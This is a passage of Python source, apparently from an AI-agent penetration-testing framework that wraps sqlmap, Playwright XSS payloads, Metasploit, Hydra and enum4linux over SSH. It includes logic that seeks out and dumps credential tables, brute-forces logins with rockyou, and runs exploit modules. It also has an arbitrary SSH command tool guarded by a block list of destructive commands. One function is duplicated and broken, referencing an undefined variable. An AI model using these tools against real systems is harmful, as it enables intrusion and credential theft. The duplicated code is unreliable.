                f"sqlmap -u {self._sanitize_shell_arg(url)}{self._sqlmap_auth_flags()} {_cf} --batch --random-agent -D {self._sanitize_shell_arg(db)} --tables --timeout=15 2>/dev/null", timeout=120)
            result += "\n--- TABLES ---\n" + (out_tables or err_tables or "")
        else:
            # #11: auto-discover using the REAL databases sqlmap just enumerated (not a
            # hardcoded ["acuart","mysql","app","webapp"] guess that misses e.g. MSSQL apps).
            sys_dbs = {"information_schema", "mysql", "performance_schema", "sys",
                       "master", "tempdb", "model", "msdb", "pg_catalog", "sysibm",
                       # sqlmap's own status lines are "[*] starting @ ..." / "[*] ending @ ..." —
                       # never real DB names. Exclude them so a FAILED run isn't mis-parsed into a
                       # phantom DB called "starting" (which then produced a bogus "TABLES in starting").
                       "starting", "ending"}
            # Anchor to a whole-line "[*] name" (a real DB-list entry). The status lines carry
            # " @ <timestamp>" after the word, so \s*$ excludes them even without the stopwords above.
            dbs = [d for d in re.findall(r"(?m)^\[\*\]\s+([A-Za-z0-9_$]+)\s*$", out_dbs or "")
                   if d.lower() not in sys_dbs]
            if not dbs:
                # No user DBs parsed — fall back to whatever the app is currently using.
                out_cur, _e, _c = self._ssh(
                    f"sqlmap -u {self._sanitize_shell_arg(url)}{self._sqlmap_auth_flags()} {_cf} --batch --random-agent --current-db --timeout=15 2>/dev/null", timeout=90)
                result += "\n--- CURRENT DB ---\n" + (out_cur or "")
                dbs = re.findall(r"current database:\s*'?([A-Za-z0-9_$]+)'?", out_cur or "", re.IGNORECASE)
            for cand in dbs[:3]:  # bound the work to the first few real databases
                out_tables, err_tables, _ = self._ssh(
                    f"sqlmap -u {self._sanitize_shell_arg(url)}{self._sqlmap_auth_flags()} {_cf} --batch --random-agent -D {self._sanitize_shell_arg(cand)} --tables --timeout=15 2>/dev/null", timeout=120)
                tables_result = out_tables or err_tables or ""
                result += f"\n--- TABLES in {cand} ---\n" + tables_result
                # Prefer a credentials-bearing table; else the first listed table (prove impact).
                m = re.search(r"\|\s*(\w*(?:user|admin|account|credential|member|login|pass)\w*)\s*\|",
                              tables_result, re.IGNORECASE)
                target_table = m.group(1) if m else None
                if not target_table:
                    tnames = re.findall(r"\|\s*([A-Za-z0-9_$]+)\s*\|", tables_result)
                    target_table = tnames[0] if tnames else None
                if target_table:
                    out_creds, err_creds, _ = self._ssh(
                        f"sqlmap -u {self._sanitize_shell_arg(url)}{self._sqlmap_auth_flags()} --batch --random-agent -D {self._sanitize_shell_arg(cand)} "
                        f"-T {self._sanitize_shell_arg(target_table)} {_cf} --dump --timeout=15 2>/dev/null", timeout=300)
                    result += f"\n--- DUMP {cand}.{target_table} ---\n" + (out_creds or err_creds or "")
                    break
        return True, self._truncate(result)

    def _xss_context(self, body: str, payload: str) -> str:
        """Classify WHERE a reflected payload landed — the context decides exploitability and
        which breakout is needed. html-text/javascript execute directly; attribute needs a
        quote break; encoded/unknown is likely not XSS."""
        idx = (body or "").find(payload)
        if idx < 0:
            return "unknown"
        pre = body[max(0, idx - 120):idx].lower()
        if pre.rfind("<script") > pre.rfind("</script"):
            return "javascript"
        if "<!--" in pre and "-->" not in pre:
            return "html-comment"
        # An odd number of unclosed quotes before the marker → inside a tag attribute value.
        if (pre.count('"') % 2 == 1) or (pre.count("'") % 2 == 1):
            return "attribute"
        return "html-text"


    def _tool_dalfox_xss(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        out, err, code = self._ssh(
            f"dalfox url {self._sanitize_shell_arg(url)} --silence --no-color 2>/dev/null || echo 'dalfox not installed'",
            timeout=120)
        return True, self._truncate(out or err)




    def _tool_commix_test(self, args: dict) -> tuple[bool, str]:
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        out, err, code = self._ssh(
            f"commix --url={self._sanitize_shell_arg(url)} --batch --level=3 2>/dev/null || echo 'commix not installed'",
            timeout=300)
        return True, self._truncate(out or err)

    # -- Browser Automation (v7: Playwright for SPA/DOM testing) --

    def _ingest_browser_requests(self, result: dict) -> int:
        """RENDER-CRAWL → WEB_AUDIT WIRING. Fold the browser's JS-only attack surface — XHR/fetch API
        endpoints, SPA routes, and rendered forms — into self._discovered_requests, the pool that
        _tool_web_audit forwards to run_web_audit(extra_requests=...). Without this the endpoints a
        real headless browser discovers (invisible to the HTML-only crawler) are never actively
        tested by the deterministic auditor. Same-scope only (via _validate_url), deduped, capped."""
        if not isinstance(result, dict):
            return 0
        import urllib.parse as _up
        pool = getattr(self, "_discovered_requests", None)
        if pool is None:
            pool = self._discovered_requests = []
        seen = getattr(self, "_discovered_seen", None)
        if seen is None:
            seen = self._discovered_seen = set()
        cap = self._discovered_request_limit()
        added = 0

        def _add(method, url, body=None, content_type=None, headers=None):
            nonlocal added
            if len(pool) >= cap or not url or not isinstance(url, str):
                return
            vu = self._validate_url(url)          # scope + SSRF guard + normalize; "" if out-of-scope
            if not vu:
                return
            m = (method or "GET").upper()
            key = m + " " + vu.split("#")[0] + " " + (body or "")[:80]
            if key in seen:
                return
            seen.add(key)
            er = {"method": m, "url": vu}
            if body:
                er["body"] = body
            if content_type:
                er["content_type"] = content_type
            if isinstance(headers, dict) and headers:
                er["headers"] = {k: v for k, v in headers.items()
                                 if k.lower() in ("content-type", "authorization",
                                                  "x-requested-with", "accept")}
            pool.append(er)
            added += 1

        # 1) XHR/fetch/API endpoints — scan_page 'api_endpoints' / crawl_spa 'api_calls'
        for api in (result.get("api_endpoints") or result.get("api_calls") or []):
            if isinstance(api, dict):
                _add(api.get("method"), api.get("url"), api.get("post_data"),
                     api.get("content_type"), api.get("headers"))
        # 2) SPA navigable links / crawled routes -> GET targets (query params become insertion points)
        for link in (result.get("links") or result.get("unique_endpoints") or []):
            if isinstance(link, str):
                _add("GET", link)
        # 3) rendered forms (scan_page top-level + crawl_spa per-page) -> action as a target
        _forms = list(result.get("forms") or [])
        for pg in (result.get("pages") or []):
            if isinstance(pg, dict):
                _forms += (pg.get("forms") or [])
        for form in _forms:
            if isinstance(form, dict) and form.get("action"):
                method = (form.get("method") or "GET").upper()
                body = ct = None
                if method == "POST":
                    fields = {i["name"]: (i.get("value") or "test")
                              for i in (form.get("inputs") or [])
                              if isinstance(i, dict) and i.get("name")}
                    if fields:
                        body = _up.urlencode(fields)
                        ct = "application/x-www-form-urlencoded"
                _add(method, form.get("action"), body, ct)
        if added:
            print(f"    [render-crawl->web_audit] queued +{added} browser-discovered request(s) for "
                  f"active testing (pool={len(pool)})")
        return added

    def _tool_browser_scan(self, args: dict) -> tuple[bool, str]:
        """Full browser scan: render JS, intercept APIs, find forms/tokens."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        if not ModernWebScanner:
            return False, "Browser automation not available. Install: pip install playwright && playwright install chromium"
        
        try:
            import asyncio
            import concurrent.futures

            scanner = ModernWebScanner(headless=True)
            
            async def scan_and_close():
                try:
                    return await scanner.scan_page(url)
                finally:
                    await scanner.close()
            
            # Python 3.10+ deprecates asyncio.get_event_loop() outside async context.
            # Use asyncio.get_running_loop() to detect an already-running loop instead.
            try:
                asyncio.get_running_loop()
            except RuntimeError:
                running = False
            else:
                running = True
            if running:
                # A loop is running (e.g. we are inside an async framework).
                # Offload to a fresh thread so asyncio.run() can create its own loop.
                with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
                    result = pool.submit(asyncio.run, scan_and_close()).result()
            else:
                # No running loop — safe to call asyncio.run() directly.
                result = asyncio.run(scan_and_close())

            # RENDER-CRAWL -> WEB_AUDIT: queue discovered XHR/API endpoints, SPA routes and rendered
            # forms so the deterministic auditor actively tests the JS-only attack surface.
            if result.get("error"):
                return False, self._truncate(f"Browser scan incomplete: {result['error']}")
            self._ingest_browser_requests(result)
            output = []
            if result.get("title"):
                output.append(f"Title: {result['title']}")
            if result.get("frameworks"):
                # scan_page returns 'frameworks' (list[str]) — the old code read 'framework' and
                # silently dropped it.
                output.append(f"Frameworks: {', '.join(result['frameworks'])}")
            if result.get("api_endpoints"):
                # scan_page returns 'api_endpoints' (list[dict]) — the old code read 'api_calls'
                # (a different method's key) and silently dropped every discovered XHR/fetch endpoint.
                output.append(f"\nAPI Endpoints ({len(result['api_endpoints'])}):")
                for api in result['api_endpoints'][:20]:
                    output.append(f"  {api.get('method','?')} {api.get('url','')}")
            if result.get("forms"):
                output.append(f"\nForms ({len(result['forms'])}):")
                for form in result['forms'][:10]:
                    output.append(f"  {form.get('method','?')} {form.get('action','')}: {form.get('inputs','')}")
            if result.get("jwt_tokens"):
                output.append(f"\nJWT Tokens Found: {len(result['jwt_tokens'])}")
                for t in result['jwt_tokens'][:3]:
                    output.append(f"  {t[:80]}...")
            if result.get("storage"):
                output.append(f"\nStorage: {json.dumps(result['storage'], indent=2)[:500]}")
            if result.get("js_errors"):
                output.append(f"\nJS Errors: {len(result['js_errors'])}")
                for e in result['js_errors'][:5]:
                    output.append(f"  {e[:200]}")
            if result.get("prototype_pollution"):
                output.append(f"\n[!!!] CLIENT-SIDE PROTOTYPE POLLUTION ({len(result['prototype_pollution'])}) "
                              "— execution-confirmed in the browser:")
                for pp in result["prototype_pollution"]:
                    output.append(f"  via {pp.get('vector')}: {pp.get('url', '')}")
            if result.get("dom_clobbering"):
                output.append(f"\n[!!!] DOM CLOBBERING ({len(result['dom_clobbering'])}) — a named element "
                              "clobbers an undeclared global read into a sink (execution-grounded gadget):")
                for dc in result["dom_clobbering"]:
                    output.append(f"  gadget '{dc.get('name')}' ({dc.get('element','named')}) at "
                                  f"{dc.get('url','')}: {dc.get('evidence','')[:120]}")

            return True, self._truncate("\n".join(output))
        except Exception as e:
            return False, f"Browser scan error: {e}"

    def _tool_browser_crawl(self, args: dict) -> tuple[bool, str]:
        """Crawl SPA application using direct browser automation."""
        url = self._validate_url(args.get("url", ""))
        max_pages = args.get("max_pages", 20)
        if not url:
            return False, "ERROR: Invalid URL"
        if not ModernWebScanner:
            return False, "Browser automation not available."
        
        try:
            import asyncio

            scanner = ModernWebScanner(headless=True)
            
            async def crawl_and_close():
                try:
                    return await scanner.crawl_spa(url, max_pages=max_pages)
                finally:
                    await scanner.close()
            
            try:
                asyncio.get_running_loop()
            except RuntimeError:
                running = False
            else:
                running = True
            if running:
                import concurrent.futures
                with concurrent.futures.ThreadPoolExecutor() as pool:
                    result = pool.submit(asyncio.run, crawl_and_close()).result()
            else:
                result = asyncio.run(crawl_and_close())

            # RENDER-CRAWL -> WEB_AUDIT: queue crawled SPA routes + captured XHR/API calls for testing.
            self._ingest_browser_requests(result)
            # crawl_spa returns 'unique_endpoints' (the old code read 'urls' and always got []).
            urls = result if isinstance(result, list) else (result.get("unique_endpoints") or result.get("urls", []))
            output = f"[*] Browser crawl found {len(urls)} URLs:\n"
            for u in urls[:50]:
                output += f"  {u}\n"
            return True, self._truncate(output)
        except Exception as e:
            return False, f"Browser crawl error: {e}"

    def _tool_browser_xss(self, args: dict) -> tuple[bool, str]:
        """DOM XSS test using Playwright — checks if payloads execute in browser."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        param = args.get("param", "q")
        if not ModernWebScanner:
            return False, "Browser automation not available. Install: pip install playwright && playwright install chromium"
        
        try:
            import asyncio
            import urllib.parse
            import uuid as _uuid

            canary = f"domxss_{_uuid.uuid4().hex[:8]}"
            payloads = [
                f"<img src=x onerror=console.log('{canary}')>",
                f"<script>console.log('{canary}')</script>",
                f"<svg onload=console.log('{canary}')>",
                f"<details open ontoggle=console.log('{canary}')>",
            ]

            for payload in payloads:
                test_url = f"{url}?{param}={urllib.parse.quote(payload)}" if "?" not in url else f"{url}&{param}={urllib.parse.quote(payload)}"
                
                # Direct Playwright browser canary.
                result = asyncio.run(self._check_dom_xss_canary(test_url, canary))
                
                if result:
                    return True, self._truncate(
                        f"[!!!] DOM XSS CONFIRMED!\n"
                        f"Canary '{canary}' executed in browser console\n"
                        f"Payload: {payload}\n"
                        f"URL: {test_url}"
                    )

            return True, f"[*] DOM XSS not confirmed (canary: {canary})"
        except Exception as e:
            return False, f"DOM XSS test error: {e}"

    async def _check_dom_xss_canary(self, url: str, canary: str) -> bool:
        """Check if canary appears in browser console after navigating to URL (legacy mode)."""
        scanner = ModernWebScanner(headless=True)
        try:
            result = await scanner.check_dom_xss_canary(url, canary)
            return result
        except Exception:
            return False
        finally:
            await scanner.close()

    # -- Research --
    def _tool_searchsploit(self, args: dict) -> tuple[bool, str]:
        query = args.get("query", "")
        # Sanitize query — reject shell metacharacters
        if self._SHELL_METACHARS.search(query):
            return False, "ERROR: Invalid characters in search query"
        out, err, code = self._ssh(f"searchsploit {self._sanitize_shell_arg(query)}", timeout=30)
        return True, out or err

    def _tool_metasploit_search(self, args: dict) -> tuple[bool, str]:
        """Search Metasploit for exploit modules by keyword/CVE."""
        query = args.get("query", "")
        # Sanitize query — reject shell metacharacters
        if self._SHELL_METACHARS.search(query):
            return False, "ERROR: Invalid characters in search query"
        out, err, code = self._ssh(f"msfconsole -q -x 'search {self._sanitize_shell_arg(query)}; exit'", timeout=120)
        return True, out or err

    def _tool_metasploit_execute(self, args: dict) -> tuple[bool, str]:
        """Execute a Metasploit module for vulnerability validation and exploitation.
        
        Production-ready Metasploit integration with full safety controls.
        Supports both direct msfconsole execution and RPC API for production use.
        
        Args:
            module: Metasploit module path (e.g., exploit/windows/smb/ms17_010_eternalblue)
            options: Dict of module options (RHOSTS, RPORT, etc.)
            payload: Optional payload (e.g., windows/x64/meterpreter/reverse_tcp)
            timeout: Execution timeout in seconds (default: 600)
            use_rpc: Use Metasploit RPC API for production execution (default: from config)
            check_only: Run in check mode only (validate without exploitation) (default: false)
            rpc_host: RPC server host (default: from config)
            rpc_port: RPC server port (default: from config)
            rpc_user: RPC username (default: from config)
            rpc_pass: RPC password (default: from config)
        """
        def _as_bool(value, default: bool = False) -> bool:
            if isinstance(value, bool):
                return value
            if isinstance(value, (int, float)):
                return value != 0
            if isinstance(value, str):
                norm = value.strip().lower()
                if norm in ("true", "1", "yes", "on"):
                    return True
                if norm in ("false", "0", "no", "off"):
                    return False
            return default

        module = str(args.get("module", "") or "").strip()
        options = args.get("options", {})
        if isinstance(options, str):
            try:
                parsed_opts = json.loads(options)
                options = parsed_opts if isinstance(parsed_opts, dict) else {}
            except Exception:
                options = {}
        elif not isinstance(options, dict):
            options = {}
        payload = str(args.get("payload", "") or "").strip()
        try:
            timeout = max(30, min(int(args.get("timeout", 600)), 1800))
        except (TypeError, ValueError):
            timeout = 600
        check_only = _as_bool(args.get("check_only", False), False)

        # Use config values as defaults, allow override via args
        use_rpc = _as_bool(args.get("use_rpc", config.metasploit.use_rpc), bool(config.metasploit.use_rpc))
        rpc_host = args.get("rpc_host", config.metasploit.rpc_host)
        rpc_port = args.get("rpc_port", config.metasploit.rpc_port)
        rpc_user = args.get("rpc_user", config.metasploit.rpc_user)
        rpc_pass = args.get("rpc_pass", config.metasploit.rpc_pass)
        
        if not module:
            return False, "ERROR: Module path is required"
        
        # Validate module path format
        if not module.startswith(("exploit/", "auxiliary/", "post/")):
            return False, "ERROR: Invalid module path. Must start with exploit/, auxiliary/, or post/"
        
        # Validate options - require RHOSTS for exploit modules
        if module.startswith("exploit/") and "RHOSTS" not in options:
            return False, "ERROR: RHOSTS is required for exploit modules"
        
        # Validate RHOSTS is in scope
        if "RHOSTS" in options:
            rhosts = str(options["RHOSTS"])
            # Check if target is in scope
            scope_manager = getattr(self, "_scope_manager", None)
            if scope_manager and not scope_manager.is_in_scope(f"https://{rhosts}"):
                return False, f"ERROR: Target {rhosts} is not in scope"
        
        # Sanitize inputs
        if self._SHELL_METACHARS.search(module):
            return False, "ERROR: Invalid characters in module path"
        for key, value in options.items():
            if not re.fullmatch(r"[A-Za-z0-9_]+", str(key)):
                return False, f"ERROR: Invalid option name {key}"
            if self._SHELL_METACHARS.search(str(value)):
                return False, f"ERROR: Invalid characters in option {key}"
        if payload and self._SHELL_METACHARS.search(payload):
            return False, "ERROR: Invalid characters in payload"

        # Default direct mode executes msfconsole over SSH on the remote Kali/BlackArch VM
        # (matching metasploit_search and all other external security tools).
        if not use_rpc:
            cmds = [f"use {self._sanitize_shell_arg(module)}"]
            for key, value in options.items():
                cmds.append(f"set {key} {self._sanitize_shell_arg(str(value))}")
            if payload:
                cmds.append(f"set PAYLOAD {self._sanitize_shell_arg(payload)}")
            cmds.append("check" if check_only else ("exploit -z" if module.startswith("exploit/") else "run"))
            cmds.append("exit")
            msf_cmd = "msfconsole -q -x " + shlex.quote("; ".join(cmds))
            out, err, code = self._ssh(msf_cmd, timeout=timeout)
            combined = (out or err or "").strip()
            output = (
                f"[Metasploit Module Execution]\n"
                f"Module: {module}\n"
                f"Options: {options}\n"
                f"Payload: {payload}\n"
                f"Mode: SSH\n"
                f"Check-only: {check_only}\n\n"
            )
            if code == 0:
                output += f"[+] Module executed successfully\n{combined[:3000]}"
                return True, self._truncate(output)
            output += f"[-] Module execution failed (exit {code})\n{combined[:3000]}"
            return False, self._truncate(output)

        try:
            from agenticscanner.tools.network_tools import MetasploitTool
            msf = MetasploitTool(
                use_rpc=use_rpc,
                rpc_host=rpc_host,
                rpc_port=rpc_port,
                rpc_user=rpc_user,
                rpc_pass=rpc_pass
            )
            
            if check_only:
                result = msf.check_target(module, options)
            else:
                result = msf.execute_module(module, options, payload, timeout=timeout)
            
            output = f"[Metasploit Module Execution]\nModule: {module}\nOptions: {options}\nPayload: {payload}\nMode: RPC\nCheck-only: {check_only}\n\n"
            if result.success:
                output += f"[+] Module executed successfully\n{result.stdout[:3000]}"
                if result.parsed_data:
                    output += f"\nParsed data: {result.parsed_data}"
            else:
                output += f"[-] Module execution failed\n{result.stderr[:3000]}"
            
            return result.success, self._truncate(output)
        except Exception as e:
            return False, f"Metasploit execution error: {e}"

    def _tool_security_headers(self, args: dict) -> tuple[bool, str]:
        """Check security headers for a URL."""
        url = self._validate_url(args.get("url", ""))
        if not url:
            return False, "ERROR: Invalid URL"
        out, err, code = self._curl(url, head=True, timeout=20)
        if code != 0:
            return False, self._truncate(err or "Header request failed")
        headers = (out or err).lower()
        import re as _re
        issues = []
        # Check all security-relevant headers
        checks = {
            "x-frame-options": "Missing X-Frame-Options → Clickjacking risk",
            "x-content-type-options": "Missing X-Content-Type-Options → MIME sniffing risk",
            "x-xss-protection": "Missing X-XSS-Protection header",
            "strict-transport-security": "Missing HSTS → Downgrade attack risk",
            "content-security-policy": "Missing CSP → XSS/injection risk",
            "referrer-policy": "Missing Referrer-Policy → Information leakage",
            "permissions-policy": "Missing Permissions-Policy → Feature abuse risk",
            "x-permitted-cross-domain-policies": "Missing X-Permitted-Cross-Domain-Policies",
        }
        for header, desc in checks.items():
            if header not in headers:
                issues.append(f"[!] {desc}")
        # Check for dangerous headers
        if "server:" in headers:
            srv = _re.search(r"server:\s*(.+)", headers)
            if srv:
                issues.append(f"[INFO] Server version disclosed: {srv.group(1).strip()}")
        if "x-powered-by:" in headers:
            xpb = _re.search(r"x-powered-by:\s*(.+)", headers)
            if xpb:
                issues.append(f"[INFO] Technology disclosed: {xpb.group(1).strip()}")
        result = f"Headers for {url}:\n{out or err}\n\n"
        if issues:
            result += f"FINDINGS ({len(issues)} issues):\n" + "\n".join(issues)
        else:
            result += "All security headers present."
        return True, self._truncate(result)

    def _tool_ssh_command(self, args: dict) -> tuple[bool, str]:
        if not url:
            return False, "ERROR: Invalid URL"
        out, err, code = self._curl(url, head=True, timeout=20)
        if code != 0:
            return False, self._truncate(err or "Header request failed")
        headers = (out or err).lower()
        import re as _re
        issues = []
        # Check all security-relevant headers
        checks = {
            "x-frame-options": "Missing X-Frame-Options → Clickjacking risk",
            "x-content-type-options": "Missing X-Content-Type-Options → MIME sniffing risk",
            "x-xss-protection": "Missing X-XSS-Protection header",
            "strict-transport-security": "Missing HSTS → Downgrade attack risk",
            "content-security-policy": "Missing CSP → XSS/injection risk",
            "referrer-policy": "Missing Referrer-Policy → Information leakage",
            "permissions-policy": "Missing Permissions-Policy → Feature abuse risk",
            "x-permitted-cross-domain-policies": "Missing X-Permitted-Cross-Domain-Policies",
        }
        for header, desc in checks.items():
            if header not in headers:
                issues.append(f"[!] {desc}")
        # Check for dangerous headers
        if "server:" in headers:
            srv = _re.search(r"server:\s*(.+)", headers)
            if srv:
                issues.append(f"[INFO] Server version disclosed: {srv.group(1).strip()}")
        if "x-powered-by:" in headers:
            xpb = _re.search(r"x-powered-by:\s*(.+)", headers)
            if xpb:
                issues.append(f"[INFO] Technology disclosed: {xpb.group(1).strip()}")
        result = f"Headers for {url}:\n{out or err}\n\n"
        if issues:
            result += f"FINDINGS ({len(issues)} issues):\n" + "\n".join(issues)
        else:
            result += "All security headers present."
        return True, self._truncate(result)


    def _tool_ssh_command(self, args: dict) -> tuple[bool, str]:
        command = args.get("command", "")
        if not command:
            return False, "No command provided"
        # Security: reject dangerous patterns in arbitrary commands
        dangerous_patterns = ['rm -rf /', 'mkfs', 'dd if=', ':(){', 'fork bomb',
                             'chmod -R 777 /', '> /dev/sd']
        cmd_lower = command.lower()
        if any(dp in cmd_lower for dp in dangerous_patterns):
            return False, "ERROR: Dangerous command pattern rejected by security validator"
        # Scope enforcement: extract URLs and IPs from command and validate
        if self._scope_manager:
            # Check URLs in command
            url_matches = re.findall(r'https?://[^\s\'"]+', command)
            for url in url_matches:
                if not self._scope_manager.is_in_scope(url):
                    return False, f"BLOCKED: {url} in command is OUT OF SCOPE"
            # Check bare IPs/hostnames after common tool keywords
            ip_matches = re.findall(r'(?:^|\s)(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})(?:\s|:|$)', command)
            for ip in ip_matches:
                if not self._scope_manager.is_in_scope(ip):
                    return False, f"BLOCKED: {ip} in command is OUT OF SCOPE"
        timeout = args.get("timeout", 120)
        out, err, code = self._ssh(command, timeout=timeout)
        return code == 0 or bool(out), self._truncate(out or err)

    # -- Proxy --
    def _tool_zap_scan(self, args: dict) -> tuple[bool, str]:
        target = args.get("target", "")
        try:
            from agenticscanner.tools.zap_tool import ZAPScanner
            zap = ZAPScanner(
                base_url=os.environ.get("ZAP_API_URL", "http://localhost:8080"),
                api_key=os.environ.get("ZAP_API_KEY", ""),
            )
            if not zap.is_available():
                return False, "ZAP not running."
            result = zap.full_scan(target)
            return True, zap.format_for_agent(result.get("alerts", {}))
        except Exception as e:
            return False, f"ZAP error: {e}"

    def _tool_zap_spider(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        try:
            from agenticscanner.tools.zap_tool import ZAPScanner
            zap = ZAPScanner(
                base_url=os.environ.get("ZAP_API_URL", "http://localhost:8080"),
                api_key=os.environ.get("ZAP_API_KEY", ""),
            )
            if not zap.is_available():
                return False, "ZAP not running."
            result = zap.spider_scan(target)
            urls = result.get("urls", [])
            return True, f"Spider found {len(urls)} URLs:\n" + "\n".join(urls[:50])
        except Exception as e:
            return False, f"ZAP spider error: {e}"

    def _tool_zap_alerts(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        try:
            from agenticscanner.tools.zap_tool import ZAPScanner
            zap = ZAPScanner(
                base_url=os.environ.get("ZAP_API_URL", "http://localhost:8080"),
                api_key=os.environ.get("ZAP_API_KEY", ""),
            )
            if not zap.is_available():
                return False, "ZAP not running."
            return True, zap.format_for_agent(zap.get_alerts_summary(target))
        except Exception as e:
            return False, f"ZAP alerts error: {e}"

    def _tool_burp_scan(self, args: dict) -> tuple[bool, str]:
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        try:
            from agenticscanner.tools.burp_tool import BurpScanner
            burp = BurpScanner(
                base_url=os.environ.get("BURP_API_URL", "http://localhost:1337"),
                api_key=os.environ.get("BURP_API_KEY", ""),
            )
            if not burp.is_available():
                return False, "Burp not running."
            result = burp.start_scan(target)
            if "error" in result:
                return False, result["error"]
            task_id = result["task_id"]
            burp.wait_for_scan(task_id, timeout=600)
            return True, burp.format_for_agent(burp.get_issues_summary(task_id))
        except Exception as e:
            return False, f"Burp error: {e}"

    # -- Meta --
    def _tool_add_finding(self, args: dict) -> tuple[bool, str]:
        """Save a finding to the engine KB — used from multi_tool context."""
        engine = getattr(self, '_engine_ref', None)
        if not engine:
            return True, "Finding recorded (no engine reference)."
        new_cat = args.get("category", "unknown").lower().strip()
        new_url = (args.get("url") or "").lower().strip()
        new_title = (args.get("title") or "").lower().strip()
        norm_url = new_url.split("?")[0] if "?" in new_url else new_url
        for ef in engine.kb.findings:
            ec = ef.category.lower().strip()
            eu = (ef.url or "").lower().strip().split("?")[0]
            if ec == new_cat and eu == norm_url:
                return False, f"DUPLICATE BLOCKED: {new_cat} finding for {norm_url} already recorded."
            if ef.title.lower().strip() == new_title:
                return False, f"DUPLICATE BLOCKED: finding with title '{ef.title}' already recorded."
        finding = Finding(
            id=f"F{len(engine.kb.findings)+1:03d}",
            severity=args.get("severity", "info"),
            category=new_cat,
            title=args.get("title", ""),
            description=args.get("description", ""),
            evidence=args.get("evidence", "")[:500],
            url=args.get("url", ""),
            tool_used="multi_tool",
            timestamp=datetime.now().isoformat(),
        )
        engine.kb.findings.append(finding)
        print(f"\n[MULTI-TOOL] [{finding.severity.upper()}] {finding.title}")
        return True, f"Finding saved: [{finding.severity}] {finding.title}"

    def _tool_add_note(self, args: dict) -> tuple[bool, str]:
        return True, "Note added."

    def _tool_finish(self, args: dict) -> tuple[bool, str]:
        return True, args.get("summary", "Pentest complete.")

    # ═══════════════════════════════════════════════════════════════
    # NEW TOOL HANDLERS (Gaps C1-C7, H1-H17, M1-M7)
    # ═══════════════════════════════════════════════════════════════

    # -- C3: CSRF Testing --




    def _tool_ssl_test(self, args: dict) -> tuple[bool, str]:
        """Test SSL/TLS configuration."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        parsed = urlparse(target if "://" in target else f"https://{target}")
        hostname = parsed.hostname or ""
        if not hostname:
            return False, "ERROR: Invalid TLS target"
        port = parsed.port or (443 if parsed.scheme == "https" else 443)
        host = self._sanitize_shell_arg(hostname)
        # Use nmap ssl scripts + openssl
        out, err, code = self._ssh(
            f"nmap --script ssl-enum-ciphers,ssl-cert -p {port} {host} 2>/dev/null || "
            f"echo '---FALLBACK---' && openssl s_client -connect {self._sanitize_shell_arg(f'{hostname}:{port}')} "
            f"-brief </dev/null 2>&1 | head -30",
            timeout=60)
        result = out or err or ""
        analysis = []
        if "SSLv3" in result or "TLSv1.0" in result:
            analysis.append("[!!!] WEAK SSL: SSLv3 or TLSv1.0 supported!")
        if "TLSv1.1" in result and "TLSv1.2" not in result:
            analysis.append("[!] TLSv1.1 only - should support TLSv1.2+")
        if "RC4" in result or "DES" in result or "NULL" in result:
            analysis.append("[!] Weak cipher suites detected!")
        if "expired" in result.lower():
            analysis.append("[!!!] SSL Certificate EXPIRED!")
        if "self-signed" in result.lower() or "self signed" in result.lower():
            analysis.append("[!] Self-signed certificate detected!")
        if not analysis:
            analysis.append("[*] SSL/TLS configuration appears reasonable.")
        return True, "\n".join(analysis) + f"\n\n{self._truncate(result)}"

    # -- C6: Open Redirect Testing --



    # -- C1/H9: JWT Testing --

    # -- C2: Brute Force (wire Hydra) --
    def _tool_hydra_brute(self, args: dict) -> tuple[bool, str]:
        """Brute force credentials using Hydra."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        service = self._sanitize_shell_arg(args.get("service", "http-post-form"))
        userlist = args.get("userlist", "/usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt")
        passlist = args.get("passlist", "/usr/share/wordlists/rockyou.txt")
        form_path = args.get("form_path", "")
        form_data = args.get("form_data", "")
        fail_string = args.get("fail_string", "Invalid")
        
        if "http" in service and form_path:
            target_str = f"{target}{form_path}:{form_data}:{fail_string}"
            out, err, code = self._ssh(
                f"hydra -L {userlist} -P {passlist} {target} {service} '{target_str}' "
                f"-t 4 -f -V 2>/dev/null | tail -30",
                timeout=300)
        else:
            out, err, code = self._ssh(
                f"hydra -L {userlist} -P {passlist} {target} {service} -t 4 -f 2>/dev/null | tail -30",
                timeout=300)
        
        result = out or err or "hydra not available or no results"
        if "successfully completed" in result.lower() or "login:" in result.lower():
            result = f"[!!!] CREDENTIALS FOUND!\n{result}"
        return True, self._truncate(result)

    # -- Network Pentest Tools --
    def _tool_smb_enum(self, args: dict) -> tuple[bool, str]:
        """Enumerate SMB shares, users, groups via enum4linux-ng."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        mode = args.get("mode", "full")  # full, shares, users
        san_target = self._sanitize_shell_arg(target)
        if mode == "shares":
            cmd = f"enum4linux-ng -S {san_target} 2>/dev/null || enum4linux -S {san_target} 2>/dev/null || smbclient -L {san_target} -N 2>/dev/null"
        elif mode == "users":
            cmd = f"enum4linux-ng -U {san_target} 2>/dev/null || enum4linux -U {san_target} 2>/dev/null"
        else:
            cmd = f"enum4linux-ng -A {san_target} 2>/dev/null || enum4linux -a {san_target} 2>/dev/null"
        out, err, code = self._ssh(cmd, timeout=300)
        return True, self._truncate(out or err or "enum4linux not available")

    def _tool_snmp_enum(self, args: dict) -> tuple[bool, str]:
        """Enumerate SNMP services on target."""
        target = self._validate_target(args.get("target") or args.get("url") or args.get("domain") or "")
        if not target:
            return False, "ERROR: Invalid target"
        community = args.get("community", "public")
